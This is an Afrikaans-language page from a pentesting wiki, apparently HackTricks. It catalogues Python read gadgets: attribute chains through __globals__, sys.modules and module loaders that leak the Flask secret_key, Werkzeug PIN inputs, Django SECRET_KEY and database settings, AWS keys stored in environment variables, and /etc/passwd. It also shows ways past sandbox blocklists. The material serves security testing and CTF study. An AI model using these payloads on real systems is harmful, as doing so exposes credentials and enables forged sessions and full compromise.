# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Python se interne leestoestelle

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

Verskillende kwesbaarhede soos [**Python-formaatstringe**](bypass-python-sandboxes/index.html#python-format-string) of [**klasbesoedeling**](class-pollution-pythons-prototype-pollution.md) kan jou moontlik in staat stel om **Python se interne data te lees, maar nie kode uit te voer nie**. Daarom sal ’n pentester hierdie leestoegang so goed moontlik moet benut om **sensitiewe voorregte te verkry en die kwesbaarheid te eskaleer**.

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask – Lees geheime sleutel

Die hoofbladsy van ’n Flask-toepassing sal waarskynlik die globale **`app`** -objek bevat waar hierdie **geheim ingestel is**.

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

In hierdie geval is dit moontlik om toegang tot hierdie objek te verkry deur enige toestel te gebruik om **toegang tot globale objekte te verkry** vanaf die [**Omseil Python-sandkaste-bladsy**](bypass-python-sandboxes/index.html).

In die geval waar **die kwesbaarheid in ’n ander Python-lêer is**, het jy ’n toestel nodig om deur lêers te navigeer totdat jy by die hooflêer uitkom, sodat jy **toegang tot die globale objek `app.secret_key` kan kry** en [**voorregte kan eskaleer** deur hierdie sleutel te ken](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).

’n Lading soos hierdie een [uit hierdie skrywe](https://ctftime.org/writeup/36082):<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

Gebruik hierdie lading om **`app.secret_key` te lees**. As die oorspronklike fout jou ook ’n skryfprimitief gee (byvoorbeeld klasbesoedeling), kan dieselfde pad gebruik word om dit te vervang en Flask-koekies met hoër voorregte te onderteken.

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug – machine_id en node-uuid

Met [**hierdie ladings uit hierdie skrywe**](https://vozec.fr/writeups/tweedle-dum-dee/) sal jy toegang tot die **machine_id** - en **uuid** -nodus kan kry, wat die **private stukkies** is wat jy nodig het om die [**Werkzeug-PIN te genereer**](../../network-services-pentesting/pentesting-web/werkzeug.md) en toegang tot die Python-konsole in `/console` te kry as die **ontfoutingsmodus geaktiveer is**:<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> Let daarop dat jy die **bediener se plaaslike pad na `app.py`** kan kry deur ’n **fout** op die webbladsy te veroorsaak wat jou **die pad sal wys**.

As die kwesbaarheid in ’n ander Python-lêer is, raadpleeg die vorige Flask-truuk om toegang tot die objekte van die hoof-Python-lêer te kry.

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django – SECRET_KEY en instellingsmodule

Die Django-instellingsobjek word in `sys.modules` gekas sodra die toepassing begin. Met slegs leesprimitiewe kan jy die **`SECRET_KEY`**, terugvalsleutels, databasisbewyse of ondertekeningsoute uitlek:

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

As die kwesbare toestel in ’n ander module is, deurloop eers die globale veranderlikes:

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS` is net so waardevol soos die huidige `SECRET_KEY`: hulle valideer steeds ou ondertekende waardes tydens sleutelrotasie.<sup>[[1]](#references)</sup> Lek ook `SESSION_ENGINE` en `SESSION_SERIALIZER` uit om vinnig vas te stel of die impak net vervalsing van koekies is, of iets ernstigers. Vir besonderhede oor die webimpak, raadpleeg die [**Django-penetrasietoetsbladsy**](../../network-services-pentesting/pentesting-web/django.md).

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>Modulelaaier-toestelle – lees bronkode en lêers

Gelaaide Python-modules behou gewoonlik ’n `__loader__`. Lêergebaseerde laaiers stel dikwels `get_source()` en `get_data()` beskikbaar, wat perfekte **leesalleen-primitiewe** is wanneer jy reeds toegang tot ’n moduleobjek het, maar nie tot `open()` nie:

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

Dit is baie nuttig om **konfigurasiemodules, bloudrukke, hulplêers of versteekte roetes** uit te dump en API-sleutels, DSN'e, vlagpaaie of bykomende toegangspunte vir gadgets te herwin.

As jy net subklassenumerasie het, soek die laaier op naam in plaas daarvan om 'n indeks hard te kodeer:

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>Globale veranderlikes van generator-/koroutienrame

As jy 'n generator-/koroutienobjek kan skep of bereik, kan sy raam globale veranderlikes uitlek **sonder dat enige funksie-`__globals__`-gadget nodig is**. Dit is nuttig teen filters wat net duplekse name blokkeer en raamkenmerke soos `gi_frame`, `ag_frame`, `cr_frame` of `f_globals` vergeet:

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

Sodra jy die raam se globale veranderlikes het, gaan presies soos met die ander gadgets voort (`sys.modules`, instellingsobjekte, `os.environ`, ens.). Onlangse sandbox-ontsnappings ontdek dit telkens weer, omdat `gi_frame` en `f_globals` nie duplekse kenmerke is nie en dikwels naïewe weierlyste ontduik.

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>Omgewingsveranderlikes / wolkbewyse via gelaaide modules

Baie tronke voer steeds êrens `os` of `sys` in. Jy kan enige bereikbare funksie se `__init__.__globals__` misbruik om na die reeds ingevoerde `os`-module oor te skakel en **omgewingsveranderlikes** uit te dump wat API-tokens, wolksleutels of vlae bevat:

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

As die subklasindeks gefiltreer word, gebruik laaiers:

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

Omgewingsveranderlikes is dikwels die enigste geheime wat nodig is om van leesregte na volle kompromittering oor te gaan (wolk-IAM-sleutels, databasis-URL'e, ondertekeningsleutels, ens.).

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Django-Unicorn-klasbesoedeling (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), weergawes wat geraak word `<0.61.0`) het **klasbesoedeling** via spesiaal saamgestelde komponentversoeke toegelaat. 'n Eienskapspad soos `__init__.__globals__` kon toegang tot globale veranderlikes van die komponentmodule en ingevoerde modules verkry; die advies wys hoe Django se `SECRET_KEY` en waardes in `os.environ` oorskryf word, eerder as 'n uitbuiting wat net leesregte bied.<sup>[[5]](#references)</sup> As 'n afsonderlike fout leestoegang tot dieselfde objekgrafiek bied, kan daardie globale veranderlikes konfigurasie en geloofsbriewe blootlê sonder dat kode-uitvoering nodig is.

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>Gadgetversamelings om kettings te vorm

Onlangse CTF's en pyjail-navorsing toon betroubare leeskettings wat slegs met eienskaptoegang en subklassenumerasie gebou is. Gemeenskapsinstandgehoue lyste soos [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker) katalogiseer honderde minimale gadgets wat jy kan kombineer om van objekte na `__globals__` te beweeg, `sys.modules` en uiteindelik sensitiewe data te bereik.<sup>[[2]](#references)</sup> Verkies **soektogte op grond van eienskappe/name** bo rou subklasindekse, omdat die posisie van `os._wrap_close`, `FileLoader`, `warnings.catch_warnings`, ens. tussen Python-weergawes en met bykomende ingevoerde biblioteke verander.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Django-dokumentasie oor kriptografiese ondertekening](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – Wiki oor Python-sandbox-gadgets](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / taakbestuurder / skrywe](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – FCSC 2023-skrywe](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [Django-Unicorn-klasbesoedelingskwesbaarheid wat lei tot RCE, XSS, DoS en omseiling van verifikasie (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
